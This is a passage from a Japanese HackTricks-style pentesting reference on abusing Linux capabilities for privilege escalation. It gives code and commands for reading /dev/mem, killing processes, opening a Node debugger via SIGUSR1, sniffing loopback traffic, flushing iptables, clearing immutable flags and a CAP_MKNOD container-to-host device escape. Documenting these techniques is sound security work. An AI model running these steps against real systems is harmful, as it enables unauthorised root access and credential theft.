dd if=/dev/mem of=/tmp/ht-rawio-proof.bin bs=1 \
  skip="${approved_physical_address}" count="${approved_byte_count}" status=none
wc -c /tmp/ht-rawio-proof.bin
sha256sum /tmp/ht-rawio-proof.bin
rm /tmp/ht-rawio-proof.bin
```

範囲を推測してはいけません。一部のMMIO領域を読み取ると副作用が生じることがあり、あるプラットフォームで有効なアドレスが、別のプラットフォームではハードウェアやカーネルメモリを制御する場合があります。カーネルメモリの変更やデバイス制御には、承認を受けたプラットフォーム固有の実証が必要です。安全な汎用の生書き込み例はありません。

## CAP_KILL

**このケイパビリティにより、カーネルで定められた条件下では、プロセスにシグナルを送信する際の権限チェックを回避できます**。<sup>[[14]](#references)</sup>

**バイナリを使った例**

このケイパビリティが **`python`** バイナリに付与されているとします。**サービスまたはソケットの設定**（あるいはサービスに関連する任意の設定ファイル）も変更できる場合、そのファイルにバックドアを仕込めます。その後、そのサービスに関連するプロセスを終了し、新しい設定ファイルがバックドアとともに実行されるのを待ちます。

```python
#Use this python code to kill arbitrary processes
import os
import signal
pgid = os.getpgid(341)
os.killpg(pgid, signal.SIGKILL)
```

**killを使った権限昇格**

killのケイパビリティがあり、**root権限（または別のユーザー権限）で実行中のnodeプログラム**がある場合、そのプログラムに**SIGUSR1シグナル**を**送信**して、**nodeデバッガーを開かせ**、そこに接続できる可能性があります。

```bash
kill -s SIGUSR1 <nodejs-ps>
# After an URL to access the debugger will appear. e.g. ws://127.0.0.1:9229/45ea962a-29dd-4cdd-be08-a6827840553d
```


{{#ref}}
../software-information/electron-cef-chromium-debugger-abuse.md
{{#endref}}


## CAP_NET_BIND_SERVICE

**このケイパビリティにより、1024未満のインターネットポートにバインドできます。** これによって、より広範な権限昇格が直接可能になるわけではありません。<sup>[[14]](#references)</sup>

**バイナリを使った例**

**`python`** にこのケイパビリティがあれば、任意のポートで待ち受け、そこから任意の別のポートに接続することもできます（サービスによっては、特権ポートからの接続を要求します）。

{{#tabs}}
{{#tab name="Listen"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0', 80))
s.listen(1)
conn, addr = s.accept()
while True:
        output = connection.recv(1024).strip();
        print(output)
```

{{#endtab}}

{{#tab name="Connect"}}

```python
import socket
s=socket.socket()
s.bind(('0.0.0.0',500))
s.connect(('10.10.10.10',500))
```

{{#endtab}}
{{#endtabs}}

## CAP_NET_RAW

[**CAP_NET_RAW**](https://man7.org/linux/man-pages/man7/capabilities.7.html)により、プロセスは**RAWソケットとPACKETソケットを作成**でき、任意のネットワークパケットを生成して送信できます。これにより、コンテナ化された環境では、パケットの偽装、トラフィックの注入、ネットワークアクセス制御の回避などのセキュリティリスクが生じる可能性があります。悪意のある攻撃者は、特に十分なファイアウォール保護がない場合、これを悪用してコンテナのルーティングに干渉したり、ホストのネットワークセキュリティを侵害したりする可能性があります。さらに、**CAP_NET_RAW**はRAW ICMPリクエストによるpingなどの操作にも対応しています。<sup>[[14]](#references)</sup>

**適切なソケットインターフェースを使えば、パケットをキャプチャできます。** これによって、より広範な権限昇格が直接可能になるわけではありません。<sup>[[14]](#references)</sup>

認証情報が露出する経路を調べる場合は、現在のアカウントで実効ケイパビリティを持つキャプチャツールを実行できること、対象のトラフィックがそのネットワーク名前空間から見えるインターフェースを通過すること、そして認証情報が平文で送信されることも確認してください。たとえば、暗号化されていないHTTP上のHTTP Basic認証情報は、キャプチャツールがループバックインターフェースにアクセスできれば観測できます。別のアカウントへの移行には、取得した認証情報が別のIDで有効であることも必要です。ファイルケイパビリティやログイン要求を観測できることだけでは、パスワードの使い回しが証明されたことにはなりません。

ワイヤレスホストでは、`reaver`などの実行可能なWPS監査ツールに有効な`CAP_NET_RAW`が付与され、さらにAPとモニターモードのインターフェースが`iw dev`で確認できることも、調査の手掛かりになります。これは、権限昇格が可能である**証拠ではありません**。APで有効なロックアウトなしにWPS PIN認証が利用でき、ワイヤレスインターフェースから到達可能で、PSKが開示される必要があります。ホストの権限が変わるのは、そのPSKがアカウントで再利用されている場合に限られます。受動的な列挙では、インターフェースのモードと機能を報告し、プローブの送信やPINの試行は行わないでください。WPS PINの脆弱性については[CERT/CC VU#723755](https://www.kb.cert.org/vuls/id/723755)を、ツールの動作については[Reaverのプロジェクトドキュメント](https://github.com/shift/reaver-wps)を参照してください。

**バイナリの例**

バイナリ **`tcpdump`** にこのケイパビリティが設定されていれば、これを使ってネットワーク情報をキャプチャできます。

```bash
getcap -r / 2>/dev/null
/usr/sbin/tcpdump = cap_net_raw+ep
```

**環境**にこのケイパビリティが付与されていれば、**`tcpdump`** を使ってトラフィックをスニッフィングすることもできます。<sup>[[14]](#references)</sup>

**バイナリの例 2**

次の例は、「**lo**」（**localhost**）インターフェースのトラフィック傍受に役立つ **`python2`** のコードです。このコードは、[https://attackdefense.pentesteracademy.com/](https://attackdefense.pentesteracademy.com)のラボ「_The Basics: CAP-NET_BIND + NET_RAW_」から引用しています。<sup>[[1]](#references)</sup>

```python
import socket
import struct

flags=["NS","CWR","ECE","URG","ACK","PSH","RST","SYN","FIN"]

def getFlag(flag_value):
    flag=""
    for i in xrange(8,-1,-1):
        if( flag_value & 1 <<i ):
            flag= flag + flags[8-i] + ","
    return flag[:-1]

s = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.htons(3))
s.setsockopt(socket.SOL_SOCKET, socket.SO_RCVBUF, 2**30)
s.bind(("lo",0x0003))

flag=""
count=0
while True:
    frame=s.recv(4096)
    ip_header=struct.unpack("!BBHHHBBH4s4s",frame[14:34])
    proto=ip_header[6]
    ip_header_size = (ip_header[0] & 0b1111) * 4
    if(proto==6):
        protocol="TCP"
        tcp_header_packed = frame[ 14 + ip_header_size : 34 + ip_header_size]
        tcp_header = struct.unpack("!HHLLHHHH", tcp_header_packed)
        dst_port=tcp_header[0]
        src_port=tcp_header[1]
        flag=" FLAGS: "+getFlag(tcp_header[4])

    elif(proto==17):
        protocol="UDP"
        udp_header_packed_ports = frame[ 14 + ip_header_size : 18 + ip_header_size]
        udp_header_ports=struct.unpack("!HH",udp_header_packed_ports)
        dst_port=udp_header[0]
        src_port=udp_header[1]

    if (proto == 17 or proto == 6):
        print("Packet: " + str(count) + " Protocol: " + protocol + " Destination Port: " + str(dst_port) + " Source Port: " + str(src_port) + flag)
        count=count+1
```

## CAP_NET_ADMIN + CAP_NET_RAW

[**CAP_NET_ADMIN**](https://man7.org/linux/man-pages/man7/capabilities.7.html)を持つと、ファイアウォール設定、ルーティングテーブル、ソケットの権限、現在のネットワーク名前空間におけるネットワークインターフェース設定など、**ネットワーク構成を変更する**権限が得られます。また、その名前空間内のインターフェースをプロミスキャスモードにできます。これにより、そのインターフェースに届くトラフィックが見える場合がありますが、それだけで他のネットワーク名前空間にある任意のインターフェースをスニッフィングできるわけではありません。<sup>[[14]](#references)</sup>

これらの操作が影響するのは、プロセスの**現在のネットワーク名前空間**です。ホストのネットワーク状態を制御するには、`--network=host`、Kubernetesの`hostNetwork: true`、または別の名前空間への移行手段が必要です。`CAP_NET_RAW`だけで汎用的なホストシェルが得られるわけではありませんが、特定のプロトコルに依存するエスケープ手法に関与した実例があります。このプロトコル固有のエスケープでは、過去のGCEで、root権限、ホストのネットワーク名前空間、`CAP_NET_ADMIN`、`CAP_NET_RAW`、平文のメタデータ通信、そしてSSHキーを注入するための競合可能なゲストエージェント要求を組み合わせていました。必要な前提条件と、現在のHTTPSメタデータに関する注意点については、[GCP - Network Docker Escape](https://cloud.hacktricks.wiki/en/pentesting-cloud/gcp-security/gcp-privilege-escalation/gcp-network-docker-escape.html)を参照してください。

**バイナリの例**

**pythonバイナリ**にこれらのケイパビリティが設定されているとしましょう。

```python
#Dump iptables filter table rules
import iptc
import pprint
json=iptc.easy.dump_table('filter',ipv6=False)
pprint.pprint(json)

#Flush iptables filter table
import iptc
iptc.easy.flush_table('filter')
```

## CAP_LINUX_IMMUTABLE

**このケイパビリティでは、immutableやappend-onlyなどのinodeフラグを変更できます。** それ自体が、より広範な権限昇格を直接可能にするわけではありません。<sup>[[14]](#references)</sup>

**バイナリの例**

ファイルがimmutableで、pythonにこのケイパビリティがある場合、**immutable属性を削除してファイルを変更可能にできます：**

```python
#Check that the file is imutable
lsattr file.sh
----i---------e--- backup.sh
```

```python
# Python code to remove the immutable flag and allow modifications
import fcntl
import os
import struct

FS_IMMUTABLE_FL = 0x00000010
FS_IOC_GETFLAGS = 0x80086601
FS_IOC_SETFLAGS = 0x40086602

fd = os.open('/path/to/file.sh', os.O_RDONLY)
flags = struct.unpack('i', fcntl.ioctl(fd, FS_IOC_GETFLAGS, struct.pack('i', 0)))[0]
fcntl.ioctl(fd, FS_IOC_SETFLAGS, struct.pack('i', flags & ~FS_IMMUTABLE_FL))
os.close(fd)

with open('/path/to/file.sh', 'a') as f:
    f.write('New content for the file\n')
```

`FS_IOC_GETFLAGS`および`FS_IOC_SETFLAGS`操作はinodeフラグを読み取り、更新します。この例では`FS_IMMUTABLE_FL`が、クリアされるimmutableフラグです。<sup>[[27]](#references)</sup>

> [!TIP]
> 通常、このimmutable属性の設定と削除には次のコマンドを使うことに注意してください。
>
> ```bash
> sudo chattr +i file.txt
> sudo chattr -i file.txt
> ```

## CAP_SYS_CHROOT

[**CAP_SYS_CHROOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html)は、`chroot(2)`システムコールの実行を可能にします。これにより、既知の手法を使って、構成の不十分な`chroot(2)`環境から脱出できる場合があります。<sup>[[11]](#references)[[14]](#references)</sup>

これは**chroot環境からの脱出機能であり、単独でコンテナからホストへ脱出する機能ではありません**。ホストのファイルシステムを公開するものでも、そのアクセス権を回避するものでもありません。ホストのルートファイルシステムがすでにマウントされているか、`/proc/<pid>/root`を介して到達可能な場合、`chroot()`はその既存のツリーをプロセスのパス名ルートにするだけです。マウント名前空間を`setns(2)`で変更するには、呼び出し元のユーザー名前空間で`CAP_SYS_CHROOT`と`CAP_SYS_ADMIN`の両方が必要であり、さらに対象のマウント名前空間を所有するユーザー名前空間で`CAP_SYS_ADMIN`が必要です。<sup>[[14]](#references)</sup>

- [さまざまなchroot環境から脱出する方法](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)。<sup>[[11]](#references)</sup>
- [chw00t: chroot脱出ツール](https://github.com/earthquake/chw00t/)

## CAP_SYS_BOOT

[**CAP_SYS_BOOT**](https://man7.org/linux/man-pages/man7/capabilities.7.html)は、`reboot(2)`システムコールによるシステムの再起動を可能にします。これには`LINUX_REBOOT_CMD_RESTART2`などのコマンドも含まれます。また、新しいクラッシュカーネルまたは署名済みのクラッシュカーネルをそれぞれ読み込むため、Linux 3.17以降では`kexec_load(2)`と`kexec_file_load(2)`も使用できます。<sup>[[14]](#references)</sup>

プライベートPID名前空間内では、サポートされている`reboot()`要求を行ってもホストは再起動せず、その名前空間のinitプロセスが終了します。したがって、ホストの再起動に影響を及ぼすには、通常はホストPID共有を通じて初期PID名前空間に入る必要があります。kexecによる乗っ取りには、さらに互換性のあるイメージ、利用可能なシステムコール、および制限の緩いロックダウンポリシーと署名ポリシーが必要です。この機能を確認するだけのために、共有ホスト上でどちらの操作も実行しないでください。

```bash
capsh --print | grep cap_sys_boot
readlink /proc/self/ns/pid /proc/1/ns/pid
command -v kexec 2>/dev/null
cat /sys/kernel/security/lockdown 2>/dev/null
```

## CAP_SYSLOG

[**CAP_SYSLOG**](https://man7.org/linux/man-pages/man7/capabilities.7.html)は、Linux 2.6.37で、`syslog(2)`呼び出しを使用する権限を特に付与する目的で、より広範な**CAP_SYS_ADMIN**から分離されました。この機能により、カーネルアドレスの公開を制御する設定`kptr_restrict`が1の場合でも、`/proc`などのインターフェースを介してカーネルアドレスを参照できます。Linux 2.6.39以降、`kptr_restrict`のデフォルト値は0であり、カーネルアドレスは公開されます。ただし、セキュリティ上の理由から、多くのディストリビューションでは値を1（uid 0以外にはアドレスを非表示）または2（常にアドレスを非表示）に設定しています。<sup>[[14]](#references)</sup>

さらに、**CAP_SYSLOG**があれば、`dmesg_restrict`が1に設定されている場合でも`dmesg`の出力にアクセスできます。こうした変更にもかかわらず、歴史的な経緯により、**CAP_SYS_ADMIN**でも引き続き`syslog`操作を実行できます。<sup>[[14]](#references)</sup>

## CAP_MKNOD

[**CAP_MKNOD**](https://man7.org/linux/man-pages/man7/capabilities.7.html)は`mknod`システムコールの機能を拡張し、通常ファイル、FIFO（名前付きパイプ）、UNIXドメインソケットだけでなく、次のような特殊ファイルも作成できるようにします。<sup>[[14]](#references)</sup>

- **S_IFCHR**：端末などのデバイスを表すキャラクタ型特殊ファイル。
- **S_IFBLK**：ディスクなどのデバイスを表すブロック型特殊ファイル。

この機能は、キャラクタデバイスやブロックデバイスなどのデバイスファイルを作成する必要があるプロセスに役立ちます。<sup>[[14]](#references)</sup>

これはDockerの文書化されたデフォルトのケーパビリティセットに含まれています。すべてのデプロイで同じデフォルトが使われていると決めつけず、実際のランタイム構成を確認してください（[Mobyのデフォルトケーパビリティ一覧](https://github.com/moby/moby/blob/master/oci/caps/defaults.go#L6-L19)）。<sup>[[19]](#references)</sup>

コンテナからの脱出では、`CAP_MKNOD`を使って、実在するホストデバイスへの不足しているハンドルを作成できます。ただし、デバイス本体を作成することは**できず**、デバイスcgroupを**回避することもできません**。一連の手順を成立させるには、次の条件が必要です。

1. デバイスの作成は名前空間化されないため、初期ユーザー名前空間で`CAP_MKNOD`が有効であること。
2. 実ホストデバイスに対応する正しいブロックデバイスまたはキャラクターデバイスの種別と、メジャー番号／マイナー番号。
3. そのデバイスを開くためのデバイス cgroup の許可。
4. 互換性のあるファイルシステム対応リーダー、またはブロックファイルシステムをマウントするための `CAP_SYS_ADMIN`。
5. ノードの作成と使用に必要なファイルシステムおよび LSM の許可。

実際のメジャー番号／マイナー番号が `252:1` である ext 系の実験用ブロックデバイスの場合、読み取り専用で検証するには次のようにします。

```bash
mknod /dev/ht-node-root b 252 1
ls -l /dev/ht-node-root
debugfs -R 'cat /etc/hostname' /dev/ht-node-root
rm /dev/ht-node-root
```

番号は `/sys/class/block/<device>/dev` の報告値に置き換えてください。ノードの作成には成功しても、開こうとすると `Operation not permitted` が返される場合は、デバイス cgroup が引き続きアクセスをブロックしています。明示的なデバイス許可がなく、Docker のデフォルトの `CAP_MKNOD` だけを持つコンテナでは、これは通常の結果です。

これとは別に、直接的なコンテナデバイスアクセスと混同してはならない、**2つの足掛かりを使ったローカル権限昇格**手法があります。初期ユーザー名前空間を共有するコンテナ内の root プロセスはブロックデバイスノードを作成でき、ホスト上の、対応する UID を持つ非特権シェルは `/proc/<container-pid>/root` を通じてそのノードを開けます。このとき open の判定はホストシェルの cgroup で行われるため、コンテナのデバイス cgroup による拒否ではデバイスを保護できなくなります。<sup>[[7]](#references)</sup>

コンテナ内でノードを作成し、既存のホスト側の足掛かりと同じ UID でプロセスを実行したままにします。

```bash
host_uid=1000 # Replace with the UID of the existing unprivileged host shell.
mknod /dev/ht-node-root b 252 1 # Replace with the real host device numbers.
chown "$host_uid" /dev/ht-node-root
chmod 600 /dev/ht-node-root
bridge_user=$(getent passwd "$host_uid" | cut -d: -f1)
if [ -z "$bridge_user" ]; then
  useradd -u "$host_uid" -M htbridge
  bridge_user=htbridge
fi
su -s /bin/sh "$bridge_user" -c 'sleep 600'
```

その UID を持つ既存のホストシェルから、スリープ状態のコンテナプロセスのホスト PID を特定し、その procfs の root をデバイスへのパスとして使います。

```bash
container_pid=<host-pid-of-the-matching-uid-process>
stat "/proc/${container_pid}/root/dev/ht-node-root"
debugfs -R 'cat /etc/hostname' "/proc/${container_pid}/root/dev/ht-node-root"
```

この一連の手順には、両方の足掛かり、ユーザー名前空間の ID マッピングまたは共有、対象 `/proc/<pid>/root` をたどる権限、正しいメジャー番号／マイナー番号を持つ実デバイス、そして open を許可する外側の cgroup が必要です。`hidepid`、ptrace アクセス規則、LSM、ファイルシステムの非互換性、またはユーザー名前空間の再マッピングによって、この手法が機能しなくなることがあります。この歴史的な手法が重要なのは、`/proc/<pid>/root` によって *コンテナの*デバイス cgroup 制限を回避できる仕組みを説明しているからです。通常どおり分離されたコンテナから `CAP_MKNOD` だけで脱出できる、という主張ではありません。<sup>[[7]](#references)</sup>

### CAP_SETPCAP

ファイルケイパビリティに対応する現在の Linux カーネルでは、**`CAP_SETPCAP`** によって、スレッドは自身の境界セットに含まれるケイパビリティを継承可能セットに追加し、境界セットからケイパビリティを削除し、securebits を変更できます。別のプロセスに任意のケイパビリティを付与することはできません。その動作が当てはまるのは、ファイルケイパビリティをサポートしない 2.6.25 より前のカーネルだけです。<sup>[[14]](#references)</sup>

`capset()` システムコールは、スレッド自身の実効・許可・継承可能セットを変更できます。ただし、新しい許可セットに既存の許可セットにないケイパビリティを含めることはできず、継承可能セットの更新にもカーネルの制約が適用されます。<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [AttackDefense (Pentester Academy) - Linux のケイパビリティによる権限昇格ラボ](https://attackdefense.pentesteracademy.com)
- [2] [Hacker's Grimoire - Linux の権限昇格](https://vulp3cula.gitbook.io/hackers-grimoire/post-exploitation/privesc-linux)
- [3] [Linux コンテナの基礎：ケイパビリティ](https://www.schutzwerk.com/en/43/posts/linux_container_capabilities/)
- [4] [Linux ケイパビリティ入門](https://linux-audit.com/linux-capabilities-101/)
- [5] [Linux ケイパビリティの活用](https://www.linuxjournal.com/article/5737)
- [6] [過剰なケイパビリティ](https://0xn3va.gitbook.io/cheat-sheets/container/escaping/excessive-capabilities#cap_sys_module)
- [7] [/proc/pid/root を介したマウント名前空間へのアクセスの悪用](https://labs.reversec.com/posts/2020/06/abusing-access-to-mount-namespaces-through-procpidroot)
- [8] [Linux ケイパビリティ：存在する理由と仕組み](https://blog.container-solutions.com/linux-capabilities-why-they-exist-and-how-they-work)
- [9] [Linux のケイパビリティを理解する](https://blog.ploetzli.ch/2014/understanding-linux-capabilities/)
- [10] [ptrace が許可されている場合に seccomp を回避する PoC](https://gist.github.com/thejh/8346f47e359adecd1d53)
- [11] [さまざまな chroot ソリューションから脱出する方法](https://deepsec.net/docs/Slides/2015/Chw00t_How_To_Break%20Out_from_Various_Chroot_Solutions_-_Bucsay_Balazs.pdf)
- [12] [shocker.c - Sebastian Krahmer による、CAP_DAC_READ_SEARCH を利用した元祖 Docker 脱出エクスプロイト](http://stealth.openwall.net/xSports/shocker.c)
- [13] [Docker breakout exploit analysis](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3)
- [14] [capabilities(7) - Linux マニュアルページ](https://man7.org/linux/man-pages/man7/capabilities.7.html)
- [15] [proc_pid_status(5) - Linux マニュアルページ](https://man7.org/linux/man-pages/man5/proc_pid_status.5.html)
- [16] [pam_cap(8) - Linux マニュアルページ](https://man7.org/linux/man-pages/man8/pam_cap.8.html)
- [17] [capability.conf(5) - Ubuntu マニュアルページ](https://manpages.ubuntu.com/manpages/bionic/man5/capability.conf.5.html)
- [18] [systemd.exec(5) - Linux マニュアルページ](https://man7.org/linux/man-pages/man5/systemd.exec.5.html)
- [19] [コンテナの実行 - Docker ドキュメント](https://docs.docker.com/engine/containers/run/)
- [20] [docker container run - Docker Docs](https://docs.docker.com/reference/cli/docker/container/run)
- [21] [cap_text_formats(7) - Linux マニュアルページ](https://man7.org/linux/man-pages/man7/cap_text_formats.7.html)
- [22] [getpcaps(8) - Linux マニュアルページ](https://man7.org/linux/man-pages/man8/getpcaps.8.html)
- [23] [getcap(8) - Linux マニュアルページ](https://man7.org/linux/man-pages/man8/getcap.8.html)
- [24] [amicontained](https://github.com/genuinetools/amicontained)
- [25] [setcap(8) - Linux マニュアルページ](https://man7.org/linux/man-pages/man8/setcap.8.html)
- [26] [capsh(1) - Linux マニュアルページ](https://man7.org/linux/man-pages/man1/capsh.1.html)
- [27] [ioctl_iflags(2) - Linux マニュアルページ](https://man7.org/linux/man-pages/man2/ioctl_iflags.2.html)

{{#include ../../banners/hacktricks-training.md}}
